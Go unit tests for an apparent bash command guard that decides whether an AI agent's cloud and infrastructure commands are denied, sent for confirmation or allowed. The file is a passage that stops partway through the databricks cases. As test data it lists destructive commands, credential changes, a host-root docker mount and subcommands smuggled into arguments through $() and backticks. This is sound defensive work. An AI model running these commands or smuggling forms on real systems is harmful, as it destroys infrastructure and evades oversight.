package rules

import (
	"os"
	"os/exec"
	"strconv"
	"testing"

	"github.com/usadamasa/agents-marketplace/plugins/harness/cmd/guard-bash/internal/bashguard"
	"github.com/usadamasa/agents-marketplace/plugins/harness/cmd/guard-bash/internal/ghauthor"
	"github.com/usadamasa/agents-marketplace/plugins/harness/cmd/guard-bash/internal/rules/git"
)

// evalCase は segment 1 本に対する期待値。
//
//	want      期待する判定
//	wantAllow allow リストに当たって通過したか (単に非対象で通過した場合は false)
type evalCase struct {
	name      string
	cmd       string
	want      Decision
	wantAllow bool
}

// evalCmd はコマンド文字列を hook と同じ経路で判定する。解析して簡単コマンドごとに
// Evaluate し、deny が 1 つでもあれば deny、なければ最初の ask を返す。どれも pass なら、
// allow に当たったものがあればその Pattern を残す。
func evalCmd(t testing.TB, cmd string) Verdict {
	t.Helper()
	file, err := bashguard.Parse(cmd)
	if err != nil {
		t.Fatalf("Parse(%q): %v", cmd, err)
	}
	var ask, allowed Verdict
	for _, args := range bashguard.CommandArgs(file) {
		switch v := Evaluate(args); {
		case v.Decision == Deny:
			return v
		case v.Decision == Ask && ask.Decision != Ask:
			ask = v
		case v.Decision == Pass && v.Pattern != "" && allowed.Pattern == "":
			allowed = v
		}
	}
	if ask.Decision == Ask {
		return ask
	}
	return allowed
}

// argsOf は単一の簡単コマンドの argv を返す。opt-in の判定のように、main が
// 簡単コマンド単位で呼ぶ関数のテストに使う。
func argsOf(t *testing.T, cmd string) []string {
	t.Helper()
	file, err := bashguard.Parse(cmd)
	if err != nil {
		t.Fatalf("Parse(%q): %v", cmd, err)
	}
	calls := bashguard.CommandArgs(file)
	if len(calls) != 1 {
		t.Fatalf("%q の簡単コマンドが %d 個 (1 個を想定)", cmd, len(calls))
	}
	return calls[0]
}

func runEvalCases(t *testing.T, cases []evalCase) {
	t.Helper()
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := evalCmd(t, tc.cmd)
			if got.Decision != tc.want {
				t.Errorf("Evaluate(%q).Decision = %v, want %v (pattern: %q)", tc.cmd, got.Decision, tc.want, got.Pattern)
			}
			if allowed := got.Decision == Pass && got.Pattern != ""; allowed != tc.wantAllow {
				t.Errorf("Evaluate(%q) allow 一致 = %v, want %v (pattern: %q)", tc.cmd, allowed, tc.wantAllow, got.Pattern)
			}
			if (got.Decision == Deny || got.Decision == Ask) && got.Reason == "" {
				t.Errorf("Evaluate(%q) が %v なのに Reason が空", tc.cmd, got.Decision)
			}
		})
	}
}

func TestEvaluateGcloud(t *testing.T) {
	runEvalCases(t, []evalCase{
		// 認証・クレデンシャル操作
		{"auth login", "gcloud auth login", Deny, false},
		{"auth application-default login", "gcloud auth application-default login", Deny, false},
		{"auth revoke", "gcloud auth revoke", Deny, false},
		{"auth application-default revoke", "gcloud auth application-default revoke", Deny, false},
		{"auth activate-service-account", "gcloud auth activate-service-account --key-file=key.json", Deny, false},
		{"auth login --cred-file", "gcloud auth login --cred-file=/tmp/cred.json", Deny, false},

		// 認証情報の読み取り (allow 例外)
		{"auth print-access-token", "gcloud auth print-access-token", Pass, true},
		{"auth print-access-token --account", "gcloud auth print-access-token --account=me@example.com", Pass, true},
		{"auth print-identity-token", "gcloud auth print-identity-token --audiences=https://example.com", Pass, true},
		{"auth list", "gcloud auth list --format=json", Pass, true},
		{"auth describe", "gcloud auth describe me@example.com", Pass, true},
		{"auth application-default print-access-token", "gcloud auth application-default print-access-token", Pass, true},

		// allow 例外を字面に含めても、先頭が credential 変更なら deny のまま
		{"login に list を紛れ込ませる", "gcloud auth login --account=$(gcloud auth list --format=value)", Deny, false},
		{"print-access-token を後続に置く", "gcloud auth revoke --account=x gcloud auth print-access-token", Deny, false},
		{"prefix が一致するだけの別コマンド", "gcloud auth print-access-tokenXX", Deny, false},

		// 逆向き: allow 例外の引数へ credential 変更を埋め込む。
		// shell が子プロセスを起こす 4 形態を全て塞ぐ。
		{"引数に $() で login", "gcloud auth list --format=$(gcloud auth login)", Deny, false},
		{"引数に backtick で login", "gcloud auth print-access-token --account=`gcloud auth login`", Deny, false},
		{"引数に <() で login", "gcloud auth list --format=<(gcloud auth login)", Deny, false},
		{"引数に >() で login", "gcloud auth list --format=>(gcloud auth login)", Deny, false},
		{"application-default の引数に $() で login", "gcloud auth application-default print-access-token --scopes=$(gcloud auth login)", Deny, false},

		// 子プロセスを起こさない引数・リダイレクトは通す
		{"リダイレクト (空白あり)", "gcloud auth print-access-token > /dev/null", Pass, true},
		{"リダイレクト (空白なし)", "gcloud auth print-access-token >/dev/null", Pass, true},
		{"環境変数の展開", "gcloud auth print-identity-token --audiences=$SERVICE_URL", Pass, true},
		{"format のカッコ", "gcloud auth list --format='value(account)'", Pass, true},

		// 設定変更
		{"config set", "gcloud config set project my-project", Deny, false},
		{"config unset", "gcloud config unset project", Deny, false},

		// 設定の読み取り
		{"config list", "gcloud config list", Pass, false},
		{"config get-value", "gcloud config get-value project", Pass, false},
		{"config configurations list", "gcloud config configurations list", Pass, false},

		// 書き込み操作
		{"compute instances delete", "gcloud compute instances delete my-instance --zone us-central1-a", Deny, false},
		{"container clusters delete", "gcloud container clusters delete my-cluster", Deny, false},
		{"sql instances delete", "gcloud sql instances delete my-db", Deny, false},
		{"compute instances create", "gcloud compute instances create my-vm --zone us-central1-a", Deny, false},
		{"container clusters create", "gcloud container clusters create my-cluster", Deny, false},
		{"run deploy", "gcloud run deploy my-service --image gcr.io/proj/img", Deny, false},
		{"compute instances update", "gcloud compute instances update my-vm --update-labels env=prod", Deny, false},
		{"firewall-rules create", "gcloud compute firewall-rules create allow-http --allow tcp:80", Deny, false},
		{"add-iam-policy-binding", "gcloud iam service-accounts add-iam-policy-binding sa@proj.iam --member user:a --role roles/viewer", Deny, false},
		{"compute instances start", "gcloud compute instances start my-vm", Deny, false},
		{"compute instances stop", "gcloud compute instances stop my-vm", Deny, false},

		// storage の書き込み
		{"storage rm", "gcloud storage rm gs://my-bucket/object", Deny, false},
		{"storage cp", "gcloud storage cp file.txt gs://my-bucket/", Deny, false},
		{"storage mv", "gcloud storage mv gs://src/a gs://dst/b", Deny, false},

		// read 系
		{"compute instances list", "gcloud compute instances list", Pass, false},
		{"compute instances describe", "gcloud compute instances describe my-vm", Pass, false},
		{"logging read", "gcloud logging read 'severity>=ERROR' --limit 10", Pass, false},
		{"storage ls", "gcloud storage ls gs://my-bucket", Pass, false},
		{"version", "gcloud version", Pass, false},

		// PAM の grant 申請
		{"beta pam grants create", "gcloud beta pam grants create --entitlement=e --requested-duration=3600s --justification=x --location=global --project=p", Ask, false},
		{"pam grants create", "gcloud pam grants create --entitlement=e --location=global --project=p", Ask, false},
		{"alpha pam grants create", "gcloud alpha pam grants create --entitlement=e --location=global --project=p", Ask, false},
		{"verb の後ろのフラグを並べ替えた grants create", "gcloud beta pam grants create --project=p --location=global --entitlement=e", Ask, false},
		{"verb の手前に値を取る global flag", "gcloud --project=p beta pam grants create --entitlement=e --location=global", Ask, false},
		{"verb の手前に -q", "gcloud -q pam grants create --entitlement=e --location=global --project=p", Ask, false},
		{"op run で包んだ grants create", "op run -- gcloud beta pam grants create --entitlement=e --location=global --project=p", Ask, false},
		{"pam entitlements search", "gcloud beta pam entitlements search --caller-access-type=grant-requester --location=global --project=p", Pass, false},
		{"pam entitlements describe", "gcloud beta pam entitlements describe e --location=global --project=p", Pass, false},
		{"pam grants search", "gcloud beta pam grants search --entitlement=e --caller-relationship=had-created --location=global --project=p", Pass, false},
		{"pam grants describe", "gcloud beta pam grants describe g --entitlement=e --location=global --project=p", Pass, false},
		{"pam grants list", "gcloud beta pam grants list --entitlement=e --location=global --project=p", Pass, false},
		{"pam grants withdraw", "gcloud beta pam grants withdraw g --entitlement=e --location=global --project=p", Pass, false},
		// grant 申請の外の create は deny のまま
		{"pam entitlements create", "gcloud beta pam entitlements create e --location=global --project=p", Deny, false},
		{"grants create の前方一致の別 verb", "gcloud beta pam grants create-foo --project=p", Deny, false},
		{"pam の外の noun の grants create", "gcloud beta iam pam grants create", Deny, false},
		// 未宣言の値なしフラグが pam を値として食うと、申請の形に当たらず deny に倒れる
		{"verb の手前に未宣言の値なしフラグ", "gcloud beta --dry-run pam grants create --entitlement=e", Deny, false},
		{"find -exec で申請と削除を並べる", `find . -exec gcloud pam grants create --entitlement=e \; -exec gcloud sql instances delete db \;`, Deny, false},
	})
}

func TestEvaluateTerraform(t *testing.T) {
	runEvalCases(t, []evalCase{
		{"destroy", "terraform destroy", Deny, false},
		{"destroy -auto-approve", "terraform destroy -auto-approve", Deny, false},
		{"destroy -target", "terraform destroy -target=aws_instance.web", Deny, false},
		{"-chdir の後ろの destroy", "terraform -chdir=infra destroy -auto-approve", Deny, false},
		{"-chdir の値が展開", `terraform -chdir="$DIR" destroy`, Deny, false},
		{"apply -destroy", "terraform apply -destroy", Deny, false},
		{"apply -auto-approve -destroy", "terraform apply -auto-approve -destroy", Deny, false},
		{"apply --destroy", "terraform apply --destroy", Deny, false},
		{"apply -destroy=true", "terraform apply -destroy=true", Deny, false},
		{"apply -var の後ろの -destroy", "terraform apply -var 'a=b' -destroy", Deny, false},
		{"-chdir の後ろの apply -destroy", "terraform -chdir=infra apply -destroy", Deny, false},
		{"timeout で包む", "timeout 60 terraform -chdir=infra destroy", Deny, false},
		{"bash -c の中", "bash -c 'cd infra && terraform destroy'", Deny, false},
		{"state rm", "terraform state rm aws_instance.web", Deny, false},
		{"-chdir の後ろの state rm", "terraform -chdir=infra state rm aws_instance.web", Deny, false},
		{"state rm -dry-run=false", "terraform state rm -dry-run=false aws_instance.web", Deny, false},
		{"state rm の最後の -dry-run が false", "terraform state rm -dry-run -dry-run=false aws_instance.web", Deny, false},
		// terraform は最初の位置引数でフラグの解析を止める
		{"state rm のアドレスの後ろの -dry-run", "terraform state rm aws_instance.web -dry-run", Deny, false},
		{"state rm の -- の後ろの -dry-run", "terraform state rm -- -dry-run", Deny, false},
		{"state rm の -backup の値が -dry-run", "terraform state rm -backup -dry-run aws_instance.web", Deny, false},
		{"state rm の -var の値が -dry-run", "terraform state rm -var -dry-run aws_instance.web", Deny, false},
		// -no-color は値の位置にあっても先に取り除かれる
		{"state rm の -state の値が -no-color を挟んだ -dry-run", "terraform state rm -state -no-color -dry-run aws_instance.web", Deny, false},
		{"state rm の未知のフラグ", "terraform state rm -unknown -dry-run aws_instance.web", Deny, false},
		{"workspace delete", "terraform workspace delete staging", Deny, false},
		{"workspace delete -force", "terraform workspace delete -force staging", Deny, false},
		{"-chdir の後ろの workspace delete", "terraform -chdir=infra workspace delete staging", Deny, false},
		{"workspace delete の旧名 env delete", "terraform env delete staging", Deny, false},

		{"state rm -dry-run", "terraform state rm -dry-run aws_instance.web", Pass, false},
		{"state rm --dry-run", "terraform state rm --dry-run aws_instance.web", Pass, false},
		{"state rm -dry-run=true", "terraform state rm -dry-run=true aws_instance.web", Pass, false},
		{"state rm のほかのフラグの後ろの -dry-run", "terraform state rm -no-color -lock=false -lock-timeout=3s -state x.tfstate -var 'a=b' -dry-run aws_instance.web", Pass, false},
		{"state rm -help", "terraform state rm -help", Pass, false},
		{"state list", "terraform state list", Pass, false},
		{"state show", "terraform state show aws_instance.rm", Pass, false},
		{"workspace list", "terraform workspace list", Pass, false},
		{"delete という名前の workspace", "terraform workspace select delete", Pass, false},

		{"apply", "terraform apply -auto-approve", Pass, false},
		{"apply -destroy=false", "terraform apply -destroy=false", Pass, false},
		{"plan", "terraform plan", Pass, false},
		{"plan -destroy", "terraform plan -destroy", Pass, false},
		{"plan -refresh=false", "terraform plan -refresh=false", Pass, false},
		{"-chdir の後ろの plan", "terraform -chdir=infra plan -out=p.tfplan", Pass, false},
		{"fmt -check", "terraform fmt -check -recursive", Pass, false},
		{"-version", "terraform -version", Pass, false},
		{"-v", "terraform -v", Pass, false},
		{"-help", "terraform -help", Pass, false},
		{"destroy -help", "terraform destroy -help", Pass, false},
		{"destroy という名前の引数", "terraform workspace select destroy", Pass, false},
		{"引数無し", "terraform", Pass, false},
	})
}

func TestEvaluateGsutil(t *testing.T) {
	runEvalCases(t, []evalCase{
		{"rm", "gsutil rm gs://bucket/object", Deny, false},
		{"rm -r", "gsutil rm -r gs://bucket", Deny, false},
		{"-m rm", "gsutil -m rm -r gs://bucket", Deny, false},
		{"-mq rm (束ねたフラグ)", "gsutil -mq rm -r gs://bucket", Deny, false},
		{"-m -q rb", "gsutil -m -q rb gs://bucket", Deny, false},
		{"-o の後ろの rm", "gsutil -o GSUtil:parallel_process_count=1 rm gs://bucket/object", Deny, false},
		{"-h の後ろの rm", "gsutil -h x-goog-meta-a:b rm gs://bucket/object", Deny, false},
		{"-u の後ろの rm", "gsutil -u my-project rm gs://bucket/object", Deny, false},
		{"-i の後ろの rm", "gsutil -i sa@example.com rm gs://bucket/object", Deny, false},
		{"--multithreaded --quiet rm", "gsutil --multithreaded --quiet rm gs://bucket/object", Deny, false},
		{"rb", "gsutil rb gs://bucket", Deny, false},
		{"rb -f", "gsutil rb -f gs://bucket", Deny, false},
		{"rm の別名 del", "gsutil del gs://bucket/object", Deny, false},
		{"rm の別名 delete", "gsutil delete gs://bucket/object", Deny, false},
		{"rm の別名 remove", "gsutil remove gs://bucket/object", Deny, false},
		{"rb の別名 deletebucket", "gsutil deletebucket gs://bucket", Deny, false},
		{"rb の別名 removebucket", "gsutil removebucket gs://bucket", Deny, false},
		{"rb の別名 removebuckets", "gsutil removebuckets gs://bucket", Deny, false},
		{"rb の別名 rmdir", "gsutil rmdir gs://bucket", Deny, false},
		{"xargs で包む", "xargs gsutil -m rm", Deny, false},
		{"展開だけの引数の後ろの rm", "gsutil $OPTS -m rm -r gs://bucket", Deny, false},
		// gsutil の -h は help ではない
		{"rm の末尾の -h", "gsutil rm -r gs://bucket -h", Deny, false},
		{"rm --help", "gsutil rm --help", Pass, false},
		{"rsync -d", "gsutil rsync -d ./dist gs://bucket", Deny, false},
		{"rsync -r -d", "gsutil rsync -r -d ./dist gs://bucket", Deny, false},
		{"rsync -rd (束ねたフラグ)", "gsutil rsync -rd ./dist gs://bucket", Deny, false},
		{"rsync -dr (束ねたフラグ)", "gsutil rsync -dr ./dist gs://bucket", Deny, false},
		{"-m rsync -rd", "gsutil -m rsync -rd ./dist gs://bucket", Deny, false},
		{"-o の後ろの rsync -d", "gsutil -o GSUtil:parallel_process_count=1 -mq rsync -d ./dist gs://bucket", Deny, false},
		{"rsync の -x の後ろの -d", "gsutil rsync -x '.*tmp$' -d ./dist gs://bucket", Deny, false},
		{"rsync の -x の値が -n", "gsutil rsync -x -n -d ./dist gs://bucket", Deny, false},
		{"rsync の束ねた -x の値が n", "gsutil rsync -dxn ./dist gs://bucket", Deny, false},
		{"rsync -d の末尾の -h", "gsutil rsync -d gs://bucket -h", Deny, false},
		{"rsync -d の位置引数の後ろの -n", "gsutil rsync -d ./dist gs://bucket -n", Deny, false},

		{"rsync", "gsutil -m rsync -r ./dist gs://bucket", Pass, false},
		{"rsync -d -n", "gsutil rsync -d -n ./dist gs://bucket", Pass, false},
		{"rsync -n -d", "gsutil rsync -n -d ./dist gs://bucket", Pass, false},
		{"rsync -rdn (束ねたフラグ)", "gsutil -m rsync -rdn ./dist gs://bucket", Pass, false},
		{"rsync の -x の値が -d", "gsutil rsync -x -d ./dist gs://bucket", Pass, false},
		{"rsync の束ねた -x の値に d", "gsutil rsync -rxd ./dist gs://bucket", Pass, false},
		{"rsync -d --help", "gsutil rsync -d --help", Pass, false},

		{"ls", "gsutil ls", Pass, false},
		{"ls -lh", "gsutil ls -lh gs://bucket", Pass, false},
		{"du -sh", "gsutil du -sh gs://bucket", Pass, false},
		{"cp", "gsutil -m cp -r ./dist gs://bucket/rm", Pass, false},
		{"mv", "gsutil mv gs://a/x gs://b/x", Pass, false},
		{"rm という名前の引数", "gsutil help rm", Pass, false},
		{"version", "gsutil --version", Pass, false},
	})
}

func TestEvaluateDocker(t *testing.T) {
	runEvalCases(t, []evalCase{
		{"run -v", "docker run -v /:/host alpine sh", Deny, false},
		{"run -v :ro", "docker run -v /:/host:ro alpine sh", Deny, false},
		{"run -v= ", "docker run -v=/:/host alpine sh", Deny, false},
		{"run -v に値を続ける", "docker run -v/:/host alpine sh", Deny, false},
		{"run -itv (束ねたフラグ)", "docker run -itv /:/host alpine sh", Deny, false},
		{"run --volume", "docker run --volume /:/host alpine sh", Deny, false},
		{"run --volume=", "docker run --volume=/:/host alpine sh", Deny, false},
		{"run --mount", "docker run --mount type=bind,source=/,target=/host alpine sh", Deny, false},
		{"run --mount=", "docker run --mount=type=bind,src=/,dst=/host,readonly alpine sh", Deny, false},
		{"run --mount の key が大文字", "docker run --mount type=bind,Source=/,target=/host alpine sh", Deny, false},
		{"run --mount の CSV のクォート", `docker run --mount 'type=bind,"source=/",target=/host' alpine sh`, Deny, false},
		{"2 つ目の -v", `docker run -v "$PWD":/w -v /:/host alpine sh`, Deny, false},
		{"2 つ目の --mount", "docker run --mount type=bind,src=/tmp,dst=/t --mount type=bind,src=/,dst=/host alpine sh", Deny, false},
		{"ほかのフラグの後ろ", "docker run --rm --privileged --name x -e A=1 --network host -v /:/host alpine sh", Deny, false},
		{"値が - で始まるフラグの後ろ", "docker run --memory-swap -1 -v /:/host alpine sh", Deny, false},
		{"展開だけの引数の後ろ", "docker run $OPTS -v /:/host alpine sh", Deny, false},
		{"// の形", "docker run -v //:/host alpine sh", Deny, false},
		{"/. の形", "docker run -v /.:/host alpine sh", Deny, false},
		{"/../ の形", "docker run -v /tmp/..:/host alpine sh", Deny, false},
		{"create", "docker create -v /:/host alpine sh", Deny, false},
		{"container run", "docker container run -v /:/host alpine sh", Deny, false},
		{"container create", "docker container create --mount type=bind,src=/,dst=/host alpine", Deny, false},
		{"グローバルフラグの後ろの run", "docker --context remote -D run -v /:/host alpine sh", Deny, false},
		{"-H の後ろの run", "docker -H unix:///var/run/docker.sock run -v /:/host alpine sh", Deny, false},
		{"timeout で包む", "timeout 60 docker run -v /:/host alpine sh", Deny, false},
		// イメージより後ろの -h と --help はコンテナの引数で、docker の help にならない
		{"コンテナの引数の -h", "docker run -v /:/host alpine df -h", Deny, false},
		{"コンテナの引数の --help", "docker run -v /:/host alpine sh -c 'ls /host' --help", Deny, false},
		{"timeout で包んだコンテナの引数の -h", "timeout 60 docker run -v /:/host alpine df -h", Deny, false},
		{"--help=false", "docker run --help=false -v /:/host alpine sh", Deny, false},
		{"--disable-content-trust の後ろ", "docker run --disable-content-trust alpine -v /:/host", Pass, false},
		{"グローバルフラグの値が展開", `docker --context="$CTX" run -v /:/host alpine sh`, Deny, false},
		{"container の後ろが展開", `docker container $OPTS run -v /:/host alpine sh`, Deny, false},
		{"volume-opt の device", "docker run --mount type=volume,dst=/host,volume-opt=type=none,volume-opt=o=bind,volume-opt=device=/ alpine sh", Deny, false},

		// コンテナの中で動くコマンドは、ほかの CLI のルールで判定しない
		{"exec の中の curl -X POST", "docker exec app curl -X POST http://localhost:8080/x", Pass, false},
		{"compose exec の中の curl -d", "docker compose exec web curl -d a=1 http://localhost/", Pass, false},
		{"run の中の git commit --no-verify", "docker run --rm alpine/git git commit --no-verify -m x", Pass, false},
		{"run の中の terraform destroy", "docker run --rm hashicorp/terraform terraform destroy", Pass, false},

		{"カレントディレクトリ", `docker run -v "$PWD":/w alpine sh`, Pass, false},
		{"ルート以外のパス", "docker run -v /tmp/x:/w alpine sh", Pass, false},
		{"コンテナ側だけがルート直下", "docker run --mount type=bind,src=/tmp/x,dst=/ alpine sh", Pass, false},
		{"名前付き volume", "docker run -v data:/data alpine sh", Pass, false},
		{"コロンの無い -v", "docker run -v /data alpine sh", Pass, false},
		{"コンテナの引数の -v", "docker run --rm alpine grep -v /:/host /etc/hosts", Pass, false},
		{"コンテナの引数の ls -lh", "docker run --rm alpine ls -lh /", Pass, false},
		{"exec の引数の ls -lah", "docker exec c ls -lah /x", Pass, false},
		{"run --help", "docker run --help", Pass, false},
		{"run -v --help", "docker run -v /:/host --help", Pass, false},
		{"ps --help", "docker ps --help", Pass, false},
		{"--help", "docker --help", Pass, false},
		{"-h", "docker -h", Pass, false},
		{"-v", "docker -v", Pass, false},
		{"ps", "docker ps", Pass, false},
		{"build", "docker build -t x .", Pass, false},
		{"引数無し", "docker", Pass, false},
	})
}

func TestEvaluateKubectl(t *testing.T) {
	runEvalCases(t, []evalCase{
		// 書き込み操作 (トップレベルの verb)
		{"apply", "kubectl apply -f deploy.yaml", Deny, false},
		{"create", "kubectl create configmap my-cm --from-literal=k=v", Deny, false},
		{"delete", "kubectl delete pod my-pod", Deny, false},
		{"edit", "kubectl edit deployment my-deploy", Deny, false},
		{"patch", "kubectl patch deployment my-deploy -p '{}'", Deny, false},
		{"replace", "kubectl replace -f deploy.yaml", Deny, false},
		{"scale", "kubectl scale deployment my-deploy --replicas=3", Deny, false},
		{"exec", "kubectl exec -it my-pod -- sh", Deny, false},
		{"cp", "kubectl cp my-pod:/tmp/x ./x", Deny, false},
		{"attach", "kubectl attach my-pod -i", Deny, false},
		{"debug", "kubectl debug my-pod -it --image=busybox", Deny, false},
		{"autoscale", "kubectl autoscale deployment my-deploy --max=5", Deny, false},
		{"expose", "kubectl expose deployment my-deploy --port=80", Deny, false},
		{"run", "kubectl run my-pod --image=busybox", Deny, false},
		{"label", "kubectl label pod my-pod k=v", Deny, false},
		{"annotate", "kubectl annotate pod my-pod k=v", Deny, false},
		{"cordon", "kubectl cordon my-node", Deny, false},
		{"uncordon", "kubectl uncordon my-node", Deny, false},
		{"drain", "kubectl drain my-node", Deny, false},
		{"taint", "kubectl taint node my-node k=v:NoSchedule", Deny, false},
		{"port-forward", "kubectl port-forward my-pod 8080:80", Deny, false},

		// rollout の書き込み系 (history/status は read)
		{"rollout restart", "kubectl rollout restart deployment/my-deploy", Deny, false},
		{"rollout pause", "kubectl rollout pause deployment/my-deploy", Deny, false},
		{"rollout resume", "kubectl rollout resume deployment/my-deploy", Deny, false},
		{"rollout undo", "kubectl rollout undo deployment/my-deploy", Deny, false},

		// set 配下は全て書き込み
		{"set image", "kubectl set image deployment/my-deploy app=busybox", Deny, false},
		{"set env", "kubectl set env deployment/my-deploy FOO=bar", Deny, false},

		// --context や -n を挟んでも verb の位置は変わらない
		{"--context を挟んだ delete", "kubectl --context my-ctx -n my-ns delete pod my-pod", Deny, false},

		// 値を取らない未宣言の global flag を verb の手前に置くと、宣言漏れがあれば
		// verb がそのトークンの値として食われて Deny をすり抜ける (gcloud と同じ罠)。
		// 既知の bool flag は全て宣言してあるので、verb の位置はずれない。
		{"--insecure-skip-tls-verify を挟んだ delete", "kubectl --insecure-skip-tls-verify delete pod my-pod", Deny, false},
		{"--warnings-as-errors を挟んだ exec", "kubectl --warnings-as-errors exec my-pod -- sh", Deny, false},

		// read 系
		{"get", "kubectl get pods -n my-ns", Pass, false},
		{"describe", "kubectl describe pod my-pod", Pass, false},
		{"logs", "kubectl logs my-pod", Pass, false},
		{"get with --context", "kubectl --context my-ctx -n my-ns get application my-app -o json", Pass, false},
		{"top", "kubectl top pods", Pass, false},
		{"explain", "kubectl explain pod.spec", Pass, false},
		{"api-resources", "kubectl api-resources", Pass, false},
		{"cluster-info", "kubectl cluster-info", Pass, false},
		{"version", "kubectl version", Pass, false},
		{"auth can-i", "kubectl auth can-i get pods", Pass, false},
		{"rollout status", "kubectl rollout status deployment/my-deploy", Pass, false},
		{"rollout history", "kubectl rollout history deployment/my-deploy", Pass, false},
		{"config get-contexts", "kubectl config get-contexts", Pass, false},
		{"config view", "kubectl config view", Pass, false},
		// bool flag を正しく宣言してあるので、verb を正しく読み取って read として通る。
		{"--insecure-skip-tls-verify を挟んだ get", "kubectl --insecure-skip-tls-verify get pods", Pass, false},

		// read と確認できない操作は ask へ落ちる (列挙から漏れた書き込みの fail-closed)
		{"config set-context", "kubectl config set-context my-ctx --namespace=my-ns", Ask, false},
		{"config use-context", "kubectl config use-context my-ctx", Ask, false},
		{"certificate approve", "kubectl certificate approve my-csr", Ask, false},
		{"auth reconcile", "kubectl auth reconcile -f role.yaml", Ask, false},
		{"proxy", "kubectl proxy", Ask, false},
		{"plugin", "kubectl plugin list", Ask, false},
		// diff は KUBECTL_EXTERNAL_DIFF 経由で任意コマンドを実行しうるため read 扱いにしない。
		{"diff", "kubectl diff -f deploy.yaml", Ask, false},
		// --raw は証明書・token を平文で出すため read 扱いにしない。
		{"config view --raw", "kubectl config view --raw", Ask, false},
		{"config view --flatten", "kubectl config view --flatten", Ask, false},

		// --kubeconfig は任意のファイルを指せ、exec credential plugin 経由で
		// 任意コマンドを実行しうるため、read/write を問わず deny する。
		{"--kubeconfig を指定した get", "kubectl --kubeconfig ./tmp/evil.yaml get pods", Deny, false},
		{"--kubeconfig= 密着形", "kubectl --kubeconfig=./tmp/evil.yaml get pods", Deny, false},
	})
}

func TestEvaluateDatabricks(t *testing.T) {
	runEvalCases(t, []evalCase{
		{"auth login", "databricks auth login --host https://example.com", Deny, false},
		{"auth token", "databricks auth token --host https://example.com", Deny, false},
		{"auth switch", "databricks auth switch --profile dev", Deny, false},
		{"auth env", "databricks auth env --host https://example.com", Deny, false},
		{"configure", "databricks configure --host https://example.com", Deny, false},

		// 認証の読み取り系
		{"auth describe", "databricks auth describe", Pass, false},
		{"auth profiles", "databricks auth profiles", Pass, false},

		{"clusters delete", "databricks clusters delete --cluster-id 1234", Deny, false},
		{"jobs delete", "databricks jobs delete --job-id 5678", Deny, false},
		{"clusters create", `databricks clusters create --json '{"cluster_name":"test"}'`, Deny, false},
		{"jobs create", `databricks jobs create --json '{"name":"job"}'`, Deny, false},
		{"jobs update", `databricks jobs update --job-id 123 --json '{"name":"new"}'`, Deny, false},
		{"jobs run-now", "databricks jobs run-now --job-id 123", Deny, false},
		{"clusters start", "databricks clusters start --cluster-id abc", Deny, false},

		{"fs rm", "databricks fs rm dbfs:/path/to/file", Deny, false},
		{"fs cp", "databricks fs cp local.txt dbfs:/dest/", Deny, false},
		{"fs mkdir", "databricks fs mkdir dbfs:/new-dir", Deny, false},

		{"workspace import", "databricks workspace import /Users/me/nb notebook.py", Deny, false},
		{"workspace delete", "databricks workspace delete /Users/me/nb", Deny, false},

		// 汎用 REST 呼び出し。delete / patch は verb の deny が拾い、残りは ask。
		{"api post sql statements", `databricks api post /api/2.0/sql/statements --profile example-profile --json '{"statement":"DELETE FROM t"}'`, Ask, false},
		{"api post jobs create", "databricks api post /api/2.1/jobs/create --json @./tmp/job.json", Ask, false},
		{"api put", "databricks api put /api/2.0/workspace-conf --json '{}'", Ask, false},
		{"api delete", "databricks api delete /api/2.1/jobs/delete --json '{}'", Deny, false},
		{"api patch", "databricks api patch /api/2.1/unity-catalog/tables/t --json '{}'", Deny, false},
		{"api get", "databricks api get /api/2.0/clusters/list --profile example-profile", Pass, false},

		// read の語彙に無い verb は ask へ落ちる (列挙漏れを通さない)。
		{"bundle deploy", "databricks bundle deploy --target dev", Ask, false},
		{"bundle run", "databricks bundle run my_job", Ask, false},
		{"bundle deployment bind", "databricks bundle deployment bind my_job 123", Ask, false},
		{"sync", "databricks sync ./src /Workspace/x", Ask, false},
		{"secrets put-secret", "databricks secrets put-secret myscope mykey --string-value v", Ask, false},
		{"未知の verb", "databricks clusters frobnicate --cluster-id 1234", Ask, false},
		{"account の未知の verb", "databricks account metastores frobnicate", Ask, false},
		// 末尾の引数が read の verb に前方一致しても read 扱いにしない。
		{"bundle run get_data", "databricks bundle run get_data", Ask, false},

		{"clusters list", "databricks clusters list", Pass, false},
		{"clusters get", "databricks clusters get --cluster-id 1234", Pass, false},
		{"jobs list", "databricks jobs list", Pass, false},
		{"jobs list-runs", "databricks jobs list-runs --job-id 123", Pass, false},
		{"jobs get-run-output", "databricks jobs get-run-output --run-id 1", Pass, false},
		{"workspace export-dir", "databricks workspace export-dir /Users/me ./local", Pass, false},
		{"secrets list-scopes", "databricks secrets list-scopes", Pass, false},
		{"bundle validate", "databricks bundle validate --target dev", Pass, false},
		{"bundle summary", "databricks bundle summary", Pass, false},
		{"current-user me", "databricks current-user me --profile example-profile", Pass, false},
		// noun に数字を含む形 (workspace-settings-v2 等) も read なら Pass。
		{"workspace-settings-v2 get", "databricks workspace-settings-v2 get-public-workspace-setting ai_classify --profile example-workspace-profile -o json", Pass, false},
		{"workspace-settings-v2 list", "databricks workspace-settings-v2 list-workspace-settings-metadata --profile example-workspace-profile -o json", Pass, false},
		{"workspace-settings-v2 patch", "databricks workspace-settings-v2 patch-public-workspace-setting ai_classify --profile example-workspace-profile --json '{}'", Deny, false},
		// account settings-v2 も同様。noun の "settings-v2" が Deny の "set" に
		// 前方一致して誤って Deny になっていたのを直す。
		{"account settings-v2 list", "databricks account settings-v2 list-account-settings-metadata --profile example-account-profile -o json", Pass, false},
		{"account settings-v2 get", "databricks account settings-v2 get-public-account-setting ai_classify --profile example-account-profile -o json", Pass, false},
		{"account settings-v2 patch", "databricks account settings-v2 patch-public-account-setting ai_classify --profile example-account-profile --json '{}'", Deny, false},
		// 回帰防止: verb が "set" で始まる書き込みはそのまま Deny。
		{"set-permissions", "databricks clusters set-permissions --cluster-id 1234 --json '{}'", Deny, false},
		{"account metastores list", "databricks account metastores list", Pass, false},
		{"fs ls", "databricks fs ls dbfs:/", Pass, false},
		{"fs cat", "databricks fs cat dbfs:/a.txt", Pass, false},
		{"version", "databricks version", Pass, false},

		// 他の CLI の引数に語として現れただけなら確認を出さない。
		{"gh の引数の databricks", "gh pr create --title databricks", Pass, true},
		// 他の CLI の位置引数に現れた databricks は、その CLI の noun であって databricks の実行ではない。
		// databricks の deny ではなく、先頭の CLI (pup) のルールで判定する。
		{"pup の noun の databricks (create)", "pup integrations databricks accounts create --name x", Ask, false},
